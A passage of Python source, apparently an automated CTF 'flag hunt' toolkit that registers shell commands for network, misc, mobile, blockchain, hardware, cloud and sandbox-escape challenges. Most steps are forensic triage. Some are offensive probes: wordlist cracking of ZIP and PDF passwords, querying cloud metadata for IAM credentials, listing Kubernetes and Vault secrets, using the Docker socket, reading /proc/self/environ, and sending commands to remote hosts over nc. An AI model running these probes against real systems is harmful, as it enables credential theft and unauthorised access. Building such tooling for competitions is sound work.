    b.add("Arp Hosts", "tshark -r \"${PCAP:-$PTH}\" -Y arp -T fields -e arp.src.proto_ipv4 >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["arp"])
    b.add("Tls Sni", "tshark -r \"${PCAP:-$PTH}\" -Y tls.handshake.extensions_server_name -T fields -e tls.handshake.extensions_server_name >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["sni"])
    b.add("Smb Files", "tshark -r \"${PCAP:-$PTH}\" -Y smb -T fields -e smb.path -e smb.filename >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["smb paths"])
    b.add("Raw Hexdump", "tshark -r \"${PCAP:-$PTH}\" -x | head -n 800 >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["hexdump"])
    b.add("All Streams", "P=\"${PCAP:-$PTH}\"; N=$(tshark -r \"$P\" -T fields -e tcp.stream 2>/dev/null | sort -un | tail -1); for s in $(seq 0 $(( ${N:-20} > 60 ? 60 : ${N:-20} ))); do tshark -r \"$P\" -q -z follow,tcp,ascii,$s >> \"$LOG\" 2>&1; done", ("pcap",), timeout=900, requires=(("tshark",),), locations=["all streams"])
    return b.cap("NETWORK FLAG HUNT", "Inspect captures for streams creds dns objects usb icmp wifi and protocol anomalies", ("pcap", "file"), ["strings", "streams", "dns", "ftp creds", "objects", "usb", "icmp"])


def build_misc():
    b = Builder("ctf.misc-flag-hunt", "misc")
    b.add("Archive Nesting", "mkdir -p \"$ART/n\"; cp \"$PTH\" \"$ART/n/\" 2>/dev/null; cd \"$ART/n\" || exit 0; for i in 1 2 3 4 5; do for f in *; do [ -f \"$f\" ] || continue; 7z x -y \"$f\" >/dev/null 2>&1; unzip -o \"$f\" >/dev/null 2>&1; tar -xf \"$f\" >/dev/null 2>&1; done; done", ("archive",), timeout=600, locations=["nesting"], produces=("extracted",))
    b.add("Qr Puzzle", "have zbarimg && zbarimg --raw \"$PTH\" >> \"$LOG\" 2>&1; for s in 150 300 600; do have convert && convert \"$PTH\" -resize ${s}% \"$ART/q$s.png\" 2>/dev/null && zbarimg --raw \"$ART/q$s.png\" >> \"$LOG\" 2>&1; done", ("image",), timeout=300, requires=(("zbarimg",),), locations=["qr", "scales"])
    b.add("Pdf Puzzle", "pdftotext \"$PTH\" \"$ART/t.txt\" >> \"$LOG\" 2>&1; cat \"$ART/t.txt\" >> \"$LOG\" 2>&1; pdfimages -all \"$PTH\" \"$ART/i\" >> \"$LOG\" 2>&1", ("file",), timeout=300, locations=["pdf text", "images"], produces=("extracted",))
    b.add("Office Macro", "unzip -o \"$PTH\" -d \"$ART/of\" >> \"$LOG\" 2>&1; have olevba && olevba \"$PTH\" >> \"$LOG\" 2>&1", ("file",), timeout=300, requires=(("olevba", "unzip"),), locations=["macros"], produces=("extracted",))
    b.add("Audio Puzzle", "have soxi && soxi \"$PTH\" >> \"$LOG\" 2>&1; have sox && sox \"$PTH\" -n spectrogram -o \"$ART/s.png\" >> \"$LOG\" 2>&1", ("audio",), timeout=300, requires=(("sox",),), locations=["tags", "spectrogram"])
    b.add("Morse Decode", "python3 -c 'import sys\nM={\".-\":\"A\",\"-...\":\"B\",\"-.-.\":\"C\",\"-..\":\"D\",\".\":\"E\",\"..-.\":\"F\",\"--.\":\"G\",\"....\":\"H\",\"..\":\"I\",\".---\":\"J\",\"-.-\":\"K\",\".-..\":\"L\",\"--\":\"M\",\"-.\":\"N\",\"---\":\"O\",\".--.\":\"P\",\"--.-\":\"Q\",\".-.\":\"R\",\"...\":\"S\",\"-\":\"T\",\"..-\":\"U\",\"...-\":\"V\",\".--\":\"W\",\"-..-\":\"X\",\"-.--\":\"Y\",\"--..\":\"Z\"}\nfor t in sys.argv[1].replace(\"/\",\" / \").split():\n print(\" \" if t==\"/\" else M.get(t,\"?\"),end=\"\")' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), locations=["morse"])
    b.add("Brainfuck Decode", "python3 -c 'import sys\nc=sys.argv[1];t=[0]*30000;d=0;i=0;o=[];st=[];j={}\nfor k,x in enumerate(c):\n if x==\"[\": st.append(k)\n elif x==\"]\": m=st.pop();j[k]=m;j[m]=k\nwhile i<len(c):\n x=c[i]\n if x==\">\": d+=1\n elif x==\"<\": d-=1\n elif x==\"+\": t[d]=(t[d]+1)%256\n elif x==\"-\": t[d]=(t[d]-1)%256\n elif x==\".\": o.append(chr(t[d]))\n elif x==\"[\" and t[d]==0: i=j[i]\n elif x==\"]\" and t[d]!=0: i=j[i]\n i+=1\nprint(\"\".join(o))' \"${CIPHERTEXT:-}\" >> \"$LOG\" 2>&1", ("text",), timeout=240, locations=["brainfuck"])
    b.add("Ook Decode", "printf '%s' \"${CIPHERTEXT:-}\" | sed 's/Ook\\. Ook\\./>/g;s/Ook? Ook\\./</g;s/Ook\\. Ook?/+/g;s/Ook? Ook?/-/g;s/Ook! Ook!/./g;s/Ook! Ook?/\\[/g;s/Ook? Ook!/]/g' > \"$TMP/bf\"; python3 -c 'import sys\nc=open(sys.argv[1]).read();t=[0]*30000;d=0;i=0;o=[];st=[];j={}\nfor k,x in enumerate(c):\n if x==\"[\": st.append(k)\n elif x==\"]\": m=st.pop();j[k]=m;j[m]=k\nwhile i<len(c):\n x=c[i]\n if x==\">\": d+=1\n elif x==\"<\": d-=1\n elif x==\"+\": t[d]=(t[d]+1)%256\n elif x==\"-\": t[d]=(t[d]-1)%256\n elif x==\".\": o.append(chr(t[d]))\n elif x==\"[\" and t[d]==0: i=j[i]\n elif x==\"]\" and t[d]!=0: i=j[i]\n i+=1\nprint(\"\".join(o))' \"$TMP/bf\" >> \"$LOG\" 2>&1", ("text",), timeout=240, locations=["ook"])
    b.add("Esoteric Decode", "printf '%s' \"${CIPHERTEXT:-}\" >> \"$LOG\"; printf '%s' \"${CIPHERTEXT:-}\" | base64 -d >> \"$LOG\" 2>&1; printf '%s' \"${CIPHERTEXT:-}\" | xxd -r -p >> \"$LOG\" 2>&1", ("text",), locations=["raw", "base64", "hex"])
    b.add("Password Crack", "W=\"${WORDLIST:-/usr/share/wordlists/rockyou.txt}\"; for f in \"$PTH\" \"$PTH\"/*; do case \"$f\" in *.zip) have fcrackzip && timeout 300 fcrackzip -u -D -p \"$W\" \"$f\" >> \"$LOG\" 2>&1;; *.pdf) have pdfcrack && timeout 300 pdfcrack -w \"$W\" \"$f\" >> \"$LOG\" 2>&1;; esac; done", ("file", "archive"), timeout=600, requires=(("fcrackzip", "pdfcrack"),), locations=["zip", "pdf"])
    b.add("Text Search", "grep -Eai 'flag|\"$FMT\"' \"$PTH\" | head -n 400 >> \"$LOG\" 2>&1; cat \"$PTH\" >> \"$LOG\" 2>&1", ("text", "file"), locations=["text lines"])
    b.add("Image Ocr", "have tesseract && tesseract \"$PTH\" stdout >> \"$LOG\" 2>&1; have convert && convert \"$PTH\" -resize 200% \"$ART/b.png\" 2>/dev/null && tesseract \"$ART/b.png\" stdout >> \"$LOG\" 2>&1", ("image",), timeout=300, requires=(("tesseract",),), locations=["ocr"])
    b.add("Json Sweep", "python3 -m json.tool \"$PTH\" >> \"$LOG\" 2>&1; grep -Eai 'flag|key|token|secret' \"$PTH\" >> \"$LOG\" 2>&1", ("text", "file"), locations=["json"])
    b.add("Yaml Sweep", "cat \"$PTH\" >> \"$LOG\" 2>&1; grep -Ei 'flag|secret|key' \"$PTH\" >> \"$LOG\" 2>&1", ("text", "file"), locations=["yaml"])
    b.add("Csv Sweep", "head -n 300 \"$PTH\" >> \"$LOG\" 2>&1", ("text", "file"), locations=["csv"])
    b.add("Sqlite Puzzle", "sqlite3 \"$PTH\" '.tables' >> \"$LOG\" 2>&1; sqlite3 \"$PTH\" '.dump' | head -n 500 >> \"$LOG\" 2>&1", ("file",), requires=(("sqlite3",),), locations=["tables", "dump"])
    b.add("Split Files", "cat \"$PTH\"/* >> \"$ART/j\" 2>/dev/null; file \"$ART/j\" >> \"$LOG\" 2>&1", ("dir", "file"), locations=["joined"], produces=("extracted",))
    b.add("Base64 File", "base64 -d \"$PTH\" > \"$ART/b.bin\" 2>>\"$LOG\"; file \"$ART/b.bin\" >> \"$LOG\" 2>&1; strings -n 4 \"$ART/b.bin\" >> \"$LOG\" 2>&1", ("file", "text"), locations=["decoded file"], produces=("extracted",))
    b.add("Game Save", "file \"$PTH\" >> \"$LOG\" 2>&1; strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1", ("file",), locations=["save strings"])
    b.add("Hash Match", "for a in md5 sha1 sha256; do ${a}sum \"$PTH\" >> \"$LOG\" 2>&1; done", ("file",), locations=["hashes"])
    return b.cap("MISC FLAG HUNT", "Solve mixed puzzles: nested archives qr pdf macros audio esolangs ocr sqlite", ("file", "text", "archive", "image", "audio", "dir"), ["nested archives", "qr", "pdf", "macros", "spectrogram", "esolangs", "ocr"])


def build_mobile():
    b = Builder("ctf.mobile-flag-hunt", "mobile")
    b.add("Apk Strings", "strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; mkdir -p \"$ART/raw\"; unzip -o \"$PTH\" -d \"$ART/raw\" >> \"$LOG\" 2>&1", ("apk", "ipa"), timeout=300, locations=["apk strings"], produces=("apkdir",))
    b.add("Apk Decode", "have apktool && timeout 420 apktool d -f -o \"$ART/at\" \"$PTH\" >> \"$LOG\" 2>&1", ("apk",), timeout=480, requires=(("apktool",),), locations=["smali"], produces=("smali",))
    b.add("Manifest Check", "[ -f \"$ART/at/AndroidManifest.xml\" ] && cat \"$ART/at/AndroidManifest.xml\" >> \"$LOG\" 2>&1; grep -RaiE 'exported|intent-filter' \"$ART/at\" >> \"$LOG\" 2>&1", ("apk",), locations=["manifest"], consumes=("smali",))
    b.add("Resource Search", "grep -RaoE \"$FMTRE\" \"$ART/raw/res\" \"$ART/raw/assets\" 2>/dev/null >> \"$LOG\"", ("apk", "ipa"), locations=["res", "assets"], consumes=("apkdir",))
    b.add("Native Library", "find \"$ART/raw\" -name '*.so' 2>/dev/null | while read -r f; do strings -n 4 \"$f\" | grep -Ei \"$FMT\" >> \"$LOG\" 2>&1; done", ("apk",), timeout=300, locations=["native libs"], consumes=("apkdir",))
    b.add("Dex Strings", "for d in \"$ART/raw\"/*.dex; do [ -f \"$d\" ] && strings -n 4 \"$d\" >> \"$LOG\" 2>&1; done", ("apk",), timeout=300, locations=["dex"], consumes=("apkdir",))
    b.add("Jadx Sources", "have jadx && timeout 420 jadx -d \"$ART/jx\" \"$PTH\" >> \"$LOG\" 2>&1", ("apk",), timeout=480, requires=(("jadx",),), locations=["java sources"], produces=("sources",))
    b.add("Firebase Check", "grep -RaoE 'https://[a-z0-9-]+\\.firebaseio\\.com|AIza[0-9A-Za-z_-]{35}' \"$ART/raw\" 2>/dev/null | sort -u >> \"$LOG\"; for u in $(grep -RaoE 'https://[a-z0-9-]+\\.firebaseio\\.com' \"$ART/raw\" 2>/dev/null | sort -u | head -3); do $C \"$u/.json\" >> \"$LOG\" 2>&1; done", ("apk",), timeout=240, network=True, locations=["firebase"], consumes=("apkdir",))
    b.add("Hardcoded Secrets", "grep -RaoE 'AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z_-]{35}|ghp_[0-9A-Za-z]{36}' \"$ART/raw\" 2>/dev/null >> \"$LOG\"; strings -n 6 \"$PTH\" | grep -Ei 'secret|token|apikey' >> \"$LOG\" 2>&1", ("apk",), timeout=300, locations=["keys"], consumes=("apkdir",))
    b.add("Cert Inspect", "for c in \"$ART/raw/META-INF\"/*.RSA; do [ -f \"$c\" ] && have keytool && keytool -printcert -file \"$c\" >> \"$LOG\" 2>&1; done", ("apk",), locations=["certs"], consumes=("apkdir",))
    b.add("Deep Links", "grep -RaiE 'scheme|android:host' \"$ART/at/AndroidManifest.xml\" 2>/dev/null >> \"$LOG\"; grep -RaoE '[a-z]+://[^\"<> ]+' \"$ART/at\" 2>/dev/null | head -n 120 >> \"$LOG\"", ("apk",), locations=["intent filters"])
    b.add("Smali Search", "grep -RaiE 'flag|secret|password' \"$ART/at\" --include='*.smali' >> \"$LOG\" 2>&1", ("apk",), locations=["smali constants"], consumes=("smali",))
    b.add("Assets Sweep", "find \"$ART/raw/assets\" -type f 2>/dev/null | head -n 300 >> \"$LOG\" 2>&1; grep -RaoE \"$FMTRE\" \"$ART/raw/assets\" 2>/dev/null >> \"$LOG\"", ("apk",), locations=["assets"], consumes=("apkdir",))
    b.add("Shared Prefs", "find \"$ART/raw\" -iname '*.xml' -path '*pref*' 2>/dev/null | while read -r f; do cat \"$f\" >> \"$LOG\" 2>&1; done", ("apk",), locations=["prefs"], consumes=("apkdir",))
    b.add("Sqlite Db", "find \"$ART/raw\" -iname '*.db' 2>/dev/null | while read -r f; do sqlite3 \"$f\" '.dump' | head -n 300 >> \"$LOG\" 2>&1; done", ("apk",), locations=["databases"], consumes=("apkdir",))
    b.add("Ipa Sweep", "unzip -o \"$PTH\" -d \"$ART/ipa\" >> \"$LOG\" 2>&1; find \"$ART/ipa\" -name '*.plist' | head -n 60 | while read -r f; do have plutil && plutil -p \"$f\" >> \"$LOG\" 2>&1; done", ("ipa",), timeout=300, locations=["plist"], produces=("extracted",))
    b.add("Unity Assets", "find \"$ART/raw\" -name '*.assets' -o -name 'globalgamemanagers' 2>/dev/null | while read -r f; do strings -n 6 \"$f\" | head -n 300 >> \"$LOG\" 2>&1; done", ("apk",), timeout=300, locations=["unity"], consumes=("apkdir",))
    b.add("Flutter Blob", "find \"$ART/raw\" -name 'libapp.so' 2>/dev/null | while read -r f; do strings -n 6 \"$f\" >> \"$LOG\" 2>&1; done", ("apk",), timeout=300, locations=["flutter"], consumes=("apkdir",))
    b.add("Keystore Check", "for k in \"$ART/raw\"/*.keystore \"$ART/raw\"/*.jks; do [ -f \"$k\" ] && have keytool && keytool -list -v -keystore \"$k\" -storepass '' >> \"$LOG\" 2>&1; done", ("apk",), locations=["keystore"], consumes=("apkdir",))
    b.add("Android Backup", "have abe && abe unpack \"$PTH\" \"$ART/ab\" >> \"$LOG\" 2>&1; tar -xf \"$PTH\" -C \"$ART/ab\" >> \"$LOG\" 2>&1", ("apk", "archive"), timeout=300, locations=["backup"], produces=("extracted",))
    return b.cap("MOBILE FLAG HUNT", "Triage apk ipa dex resources secrets firebase certs deeplinks and storage", ("apk", "ipa", "archive", "file"), ["apk strings", "manifest", "assets", "dex", "native", "firebase", "keystore"])


def build_chain():
    b = Builder("ctf.blockchain-flag-hunt", "chain")
    b.add("Contract Strings", "[ -f \"$PTH\" ] && strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; [ -n \"${ADDRESS:-}\" ] && $C -H 'Content-Type: application/json' -d '{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getCode\",\"params\":[\"'\"$ADDRESS\"'\",\"latest\"]}' \"${RPC:-https://eth.llamarpc.com}\" >> \"$LOG\" 2>&1", ("contract", "file"), timeout=240, network=True, locations=["strings", "getCode"])
    b.add("Solidity Search", "grep -nE 'flag|secret|private|owner|require' \"$PTH\" >> \"$LOG\" 2>&1; cat \"$PTH\" >> \"$LOG\" 2>&1", ("contract", "text"), locations=["state vars"])
    b.add("Bytecode Strings", "xxd -r -p \"$PTH\" > \"$ART/code.bin\" 2>/dev/null; strings -n 4 \"$ART/code.bin\" >> \"$LOG\" 2>&1", ("contract", "file"), locations=["bytecode"], produces=("bytecode",))
    b.add("Address Search", "grep -aoE '0x[0-9a-fA-F]{40}' \"$PTH\" | sort -u >> \"$LOG\" 2>&1; grep -aoE '0x[0-9a-fA-F]{64}' \"$PTH\" | sort -u >> \"$LOG\" 2>&1", ("contract", "text"), locations=["addresses", "hashes"])
    b.add("Abi Decode", "python3 -c 'import sys,re\nfor m in re.findall(r\"0x[0-9a-fA-F]{64,}\",open(sys.argv[1]).read())[:20]:\n print(bytes.fromhex(m[2:]).decode(\"latin1\",\"ignore\"))' \"$PTH\" >> \"$LOG\" 2>&1", ("contract", "text"), locations=["calldata"])
    b.add("Rpc Query", "for m in eth_blockNumber eth_chainId web3_clientVersion; do $C -H 'Content-Type: application/json' -d '{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"'\"$m\"'\",\"params\":[]}' \"${RPC:-https://eth.llamarpc.com}\" >> \"$LOG\" 2>&1; done", ("contract", "web"), timeout=240, network=True, locations=["chain id"])
    b.add("Storage Read", "for i in 0 1 2 3 4 5; do $C -H 'Content-Type: application/json' -d '{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getStorageAt\",\"params\":[\"'\"${ADDRESS:-}\"'\",\"0x'$(printf '%x' $i)'\",\"latest\"]}' \"${RPC:-https://eth.llamarpc.com}\" >> \"$LOG\" 2>&1; done", ("contract",), timeout=240, network=True, locations=["storage slots"])
    b.add("Event Logs", "$C -H 'Content-Type: application/json' -d '{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getLogs\",\"params\":[{\"address\":\"'\"${ADDRESS:-}\"'\",\"fromBlock\":\"0x0\",\"toBlock\":\"latest\"}]}' \"${RPC:-https://eth.llamarpc.com}\" >> \"$LOG\" 2>&1", ("contract",), timeout=240, network=True, locations=["event logs"])
    b.add("Secret Keys", "grep -aiE 'private|mnemonic|seed|key' \"$PTH\" >> \"$LOG\" 2>&1; grep -aoE '0x[0-9a-fA-F]{64}' \"$PTH\" | sort -u >> \"$LOG\" 2>&1", ("contract", "text"), locations=["private keys"])
    b.add("Opcode Scan", "python3 -c 'import sys,re\nO={0x00:\"STOP\",0x55:\"SSTORE\",0x54:\"SLOAD\",0xff:\"SELFDESTRUCT\"}\nh=re.sub(r\"[^0-9a-fA-F]\",\"\",open(sys.argv[1]).read())[:8000]\nfor i,x in enumerate(bytes.fromhex(h[:len(h)//2*2])):\n if x in O: print(i,O[x])' \"$PTH\" >> \"$LOG\" 2>&1", ("contract", "file"), locations=["opcodes"])
    b.add("Tx Input", "[ -n \"${TX:-}\" ] && $C -H 'Content-Type: application/json' -d '{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getTransactionByHash\",\"params\":[\"'\"$TX\"'\"]}' \"${RPC:-https://eth.llamarpc.com}\" >> \"$LOG\" 2>&1", ("contract",), timeout=240, network=True, locations=["tx input"])
    b.add("Mnemonic Check", "grep -aoE '([a-z]+ ){11,23}[a-z]+' \"$PTH\" | head -n 5 >> \"$LOG\" 2>&1", ("contract", "text"), locations=["mnemonics"])
    b.add("Constructor Args", "grep -aiE 'constructor|immutable' \"$PTH\" >> \"$LOG\" 2>&1; grep -aoE '0x[0-9a-fA-F]{64}' \"$PTH\" | head -n 30 >> \"$LOG\" 2>&1", ("contract",), locations=["constructor"])
    b.add("Selfdestruct", "grep -aiE 'selfdestruct|delegatecall' \"$PTH\" >> \"$LOG\" 2>&1", ("contract",), locations=["delegatecall"])
    b.add("Nonce Check", "$C -H 'Content-Type: application/json' -d '{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_getTransactionCount\",\"params\":[\"'\"${ADDRESS:-}\"'\",\"latest\"]}' \"${RPC:-https://eth.llamarpc.com}\" >> \"$LOG\" 2>&1", ("contract",), timeout=240, network=True, locations=["nonce"])
    b.add("Chain Id", "$C -H 'Content-Type: application/json' -d '{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_chainId\",\"params\":[]}' \"${RPC:-https://eth.llamarpc.com}\" >> \"$LOG\" 2>&1", ("contract",), timeout=240, network=True, locations=["chain id"])
    b.add("Ipfs Sweep", "grep -aoE 'Qm[1-9A-HJ-NP-Za-km-z]{44}|bafy[a-z0-9]{50,}' \"$PTH\" | sort -u >> \"$LOG\" 2>&1", ("contract", "text"), locations=["ipfs cids"])
    b.add("Merkle Clues", "grep -aiE 'merkle|proof|leaf|root' \"$PTH\" >> \"$LOG\" 2>&1", ("contract",), locations=["merkle"])
    b.add("Test Harness", "grep -aiE 'test|assert|expect|setup' \"$PTH\" | head -n 200 >> \"$LOG\" 2>&1", ("contract", "file"), locations=["tests"])
    return b.cap("BLOCKCHAIN FLAG HUNT", "Inspect contracts bytecode rpc storage logs abi data keys mnemonics chain metadata", ("contract", "file", "text", "web"), ["contract strings", "storage slots", "event logs", "tx input", "mnemonic"], True)


def build_hw():
    b = Builder("ctf.hardware-flag-hunt", "hw")
    b.add("Firmware Extract", "mkdir -p \"$ART/fw\"; have binwalk && timeout 420 binwalk -eM -C \"$ART/fw\" \"$PTH\" >> \"$LOG\" 2>&1", ("firmware", "file"), timeout=600, requires=(("binwalk",),), locations=["extracted fs"], produces=("extracted",))
    b.add("Firmware Strings", "strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; strings -el \"$PTH\" >> \"$LOG\" 2>&1; strings -n 4 \"$PTH\" | grep -Ei 'root|admin|passwd' >> \"$LOG\" 2>&1", ("firmware", "binary"), timeout=300, locations=["strings", "creds"])
    b.add("Uart Hints", "strings -n 4 \"$PTH\" | grep -Ei 'console|ttyS|baud|115200|getty' >> \"$LOG\" 2>&1", ("firmware",), locations=["console refs"])
    b.add("Spi Flash", "file \"$PTH\" >> \"$LOG\" 2>&1; xxd \"$PTH\" | head -n 60 >> \"$LOG\" 2>&1; have mmls && mmls \"$PTH\" >> \"$LOG\" 2>&1", ("firmware", "file"), locations=["flash header"])
    b.add("Logic Capture", "have sigrok-cli && timeout 180 sigrok-cli -i \"$PTH\" >> \"$LOG\" 2>&1", ("file",), timeout=300, requires=(("sigrok-cli",),), locations=["logic decode"])
    b.add("Can Bus", "tshark -r \"${PCAP:-$PTH}\" -Y can -T fields -e can.id -e can.data >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["can frames"])
    b.add("Mqtt Broker", "have mosquitto_sub && timeout 45 mosquitto_sub -h \"$H\" -t '#' -C 25 -v >> \"$LOG\" 2>&1", ("tcp", "host"), timeout=90, network=True, requires=(("mosquitto_sub",),), locations=["mqtt topics"])
    b.add("Modbus Read", "python3 -c 'import sys\ntry:\n from pymodbus.client import ModbusTcpClient as C\n c=C(sys.argv[1]);c.connect();print(c.read_holding_registers(0,32).registers)\nexcept Exception as e: print(e)' \"$H\" >> \"$LOG\" 2>&1", ("tcp", "host"), timeout=90, network=True, locations=["holding registers"])
    b.add("I2c Eeprom", "strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; xxd \"$PTH\" | head -n 60 >> \"$LOG\" 2>&1", ("file",), locations=["eeprom head"])
    b.add("Rfid Dump", "file \"$PTH\" >> \"$LOG\" 2>&1; strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1", ("file",), locations=["mifare blocks"])
    b.add("Jtag Idcode", "have openocd && timeout 120 openocd -c 'init; scan_chain; shutdown' >> \"$LOG\" 2>&1", ("firmware", "tcp"), timeout=180, requires=(("openocd",),), locations=["jtag chain"])
    b.add("Bootloader", "strings -n 4 \"$PTH\" | grep -Ei 'u-boot|bootloader|bootargs|init=' >> \"$LOG\" 2>&1", ("firmware",), locations=["bootargs"])
    return b.cap("HARDWARE FLAG HUNT", "Inspect firmware flash dumps and bus captures for embedded flags and credentials", ("firmware", "binary", "pcap", "file"), ["firmware offsets", "console refs", "flash magic", "can frames", "mqtt"])


def build_cloud():
    b = Builder("ctf.cloud-flag-hunt", "cloud")
    b.add("S3 Bucket", "B=\"${BUCKET:-$(echo $D | cut -d. -f1)}\"; $C \"https://$B.s3.amazonaws.com/?list-type=2\" >> \"$LOG\" 2>&1; $C \"https://$B.s3.amazonaws.com/flag.txt\" >> \"$LOG\" 2>&1", ("cloud", "domain"), timeout=120, network=True, locations=["bucket list", "flag.txt"])
    b.add("Gcs Bucket", "B=\"${BUCKET:-$(echo $D | cut -d. -f1)}\"; $C \"https://storage.googleapis.com/storage/v1/b/$B/o\" >> \"$LOG\" 2>&1", ("cloud", "domain"), timeout=120, network=True, locations=["gcs list"])
    b.add("Azure Blob", "B=\"${BUCKET:-$(echo $D | cut -d. -f1)}\"; $C \"https://$B.blob.core.windows.net/?comp=list\" >> \"$LOG\" 2>&1", ("cloud", "domain"), timeout=120, network=True, locations=["blob list"])
    b.add("Instance Metadata", "$C \"http://169.254.169.254/latest/meta-data/\" >> \"$LOG\" 2>&1; $C -H 'Metadata-Flavor: Google' \"http://169.254.169.254/computeMetadata/v1/instance/attributes/\" >> \"$LOG\" 2>&1", ("cloud", "host", "web"), timeout=120, network=True, locations=["aws metadata", "gcp attributes"])
    b.add("User Data", "$C \"http://169.254.169.254/latest/user-data\" >> \"$LOG\" 2>&1", ("cloud", "host"), timeout=120, network=True, locations=["user-data"])
    b.add("Iam Credentials", "$C \"http://169.254.169.254/latest/meta-data/iam/security-credentials/\" >> \"$LOG\" 2>&1", ("cloud", "host"), timeout=120, network=True, locations=["iam creds"])
    b.add("K8s Api", "for p in /api /api/v1/pods /api/v1/secrets; do $C -k \"https://$H:6443$p\" >> \"$LOG\" 2>&1; $C \"http://$H:8001$p\" >> \"$LOG\" 2>&1; done", ("cloud", "host"), timeout=180, network=True, locations=["pods", "secrets"])
    b.add("Kubeconfig", "find \"$PTH\" -name 'config' -path '*kube*' 2>/dev/null | while read -r f; do cat \"$f\" >> \"$LOG\" 2>&1; done", ("file", "dir"), locations=["kubeconfig"])
    b.add("Docker Socket", "$C --unix-socket /var/run/docker.sock \"http://localhost/containers/json\" >> \"$LOG\" 2>&1; $C \"http://$H:2375/containers/json\" >> \"$LOG\" 2>&1", ("cloud", "host"), timeout=120, network=True, locations=["docker api"])
    b.add("Terraform State", "for p in /terraform.tfstate /.terraform/terraform.tfstate; do $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("cloud", "web"), timeout=180, network=True, locations=["tfstate"])
    b.add("Lambda Env", "$C \"http://$H:9001/2015-03-31/functions/\" >> \"$LOG\" 2>&1; $C \"http://$H:4566/restapis\" >> \"$LOG\" 2>&1", ("cloud", "host"), timeout=120, network=True, locations=["lambda", "localstack"])
    b.add("Vault Check", "$C \"http://$H:8200/v1/sys/health\" >> \"$LOG\" 2>&1; $C \"http://$H:8200/v1/secret/data/flag\" >> \"$LOG\" 2>&1", ("cloud", "host"), timeout=120, network=True, locations=["vault"])
    return b.cap("CLOUD FLAG HUNT", "Check buckets metadata services k8s docker terraform and secret stores", ("cloud", "web", "host", "domain"), ["bucket list", "metadata", "iam", "k8s", "tfstate"], True)


def build_jail():
    b = Builder("ctf.jail-flag-hunt", "jail")
    b.add("Local Flag Read", "for f in /flag /flag.txt /home/*/flag* ./flag*; do [ -e \"$f\" ] && cat \"$f\" >> \"$LOG\" 2>&1; done", ("tcp", "host", "dir"), locations=["/flag", "cwd"])
    b.add("Proc Read", "[ -e /proc/self/environ ] && tr '\\0' '\\n' < /proc/self/environ >> \"$LOG\" 2>&1; cat /proc/self/cmdline >> \"$LOG\" 2>&1", ("file", "dir"), locations=["/proc/self/environ"])
    b.add("Restricted Bash", "[ -f \"$PTH\" ] && bash \"$PTH\" <<< 'echo $-; echo $PATH; ls' >> \"$LOG\" 2>&1; help >> \"$LOG\" 2>&1", ("file",), locations=["shell flags"])
    b.add("Path Escape", "for c in /bin/cat /usr/bin/vi /usr/bin/less /usr/bin/find /usr/bin/awk; do [ -x \"$c\" ] && echo \"$c ok\" >> \"$LOG\"; done; /bin/cat /flag 2>/dev/null >> \"$LOG\"", ("tcp", "dir"), locations=["absolute binaries"])
    b.add("Python Escape", "python3 -c 'import os; print(os.listdir(\"/\")); print(open(\"/flag\").read())' >> \"$LOG\" 2>&1", ("tcp", "file"), locations=["os.listdir"])
    b.add("Bash Builtins", "enable -a >> \"$LOG\" 2>&1; declare -F >> \"$LOG\" 2>&1", ("tcp",), locations=["builtins"])
    b.add("Ld Preload", "ldconfig -p >> \"$LOG\" 2>&1; env >> \"$LOG\" 2>&1", ("tcp",), locations=["env"])
    b.add("Remote Banner", "[ -n \"${PORT:-$P}\" ] && timeout 8 bash -c \"echo | nc -w 3 $H ${PORT:-$P}\" >> \"$LOG\" 2>&1", ("tcp", "host"), timeout=60, network=True, requires=(("nc",),), locations=["banner"])
    b.add("Remote Commands", "O=\"${PORT:-$P}\"; for c in 'ls' 'cat flag' 'cat /flag' 'id'; do printf '%s\\n' \"$c\" | timeout 8 nc -w 3 \"$H\" \"$O\" >> \"$LOG\" 2>&1; done", ("tcp", "host"), timeout=180, network=True, requires=(("nc",),), locations=["ls", "cat /flag"])
    b.add("Payload Hints", "printf '%s' \"${PAYLOAD:-}\" >> \"$LOG\"; [ -f \"$PTH\" ] && strings -n 4 \"$PTH\" | grep -Ei 'flag|escape' >> \"$LOG\" 2>&1", ("tcp", "file"), locations=["payload hint"])
    b.add("Devices Check", "ls -la /dev >> \"$LOG\" 2>&1; cat /proc/mounts >> \"$LOG\" 2>&1", ("tcp", "dir"), locations=["/dev"])
    b.add("Sudo Check", "sudo -n -l >> \"$LOG\" 2>&1; find / -maxdepth 3 -name 'flag*' 2>/dev/null >> \"$LOG\" 2>&1", ("tcp", "dir"), timeout=120, locations=["sudo"])
    return b.cap("JAIL FLAG HUNT", "Probe restricted shells and sandboxes for escapes and flag reads", ("tcp", "host", "file", "dir"), ["/flag", "/proc/self/environ", "builtins", "banner", "sudo"], True)


def build_auto():
    b = Builder("ctf.auto-flag-hunt", "auto")
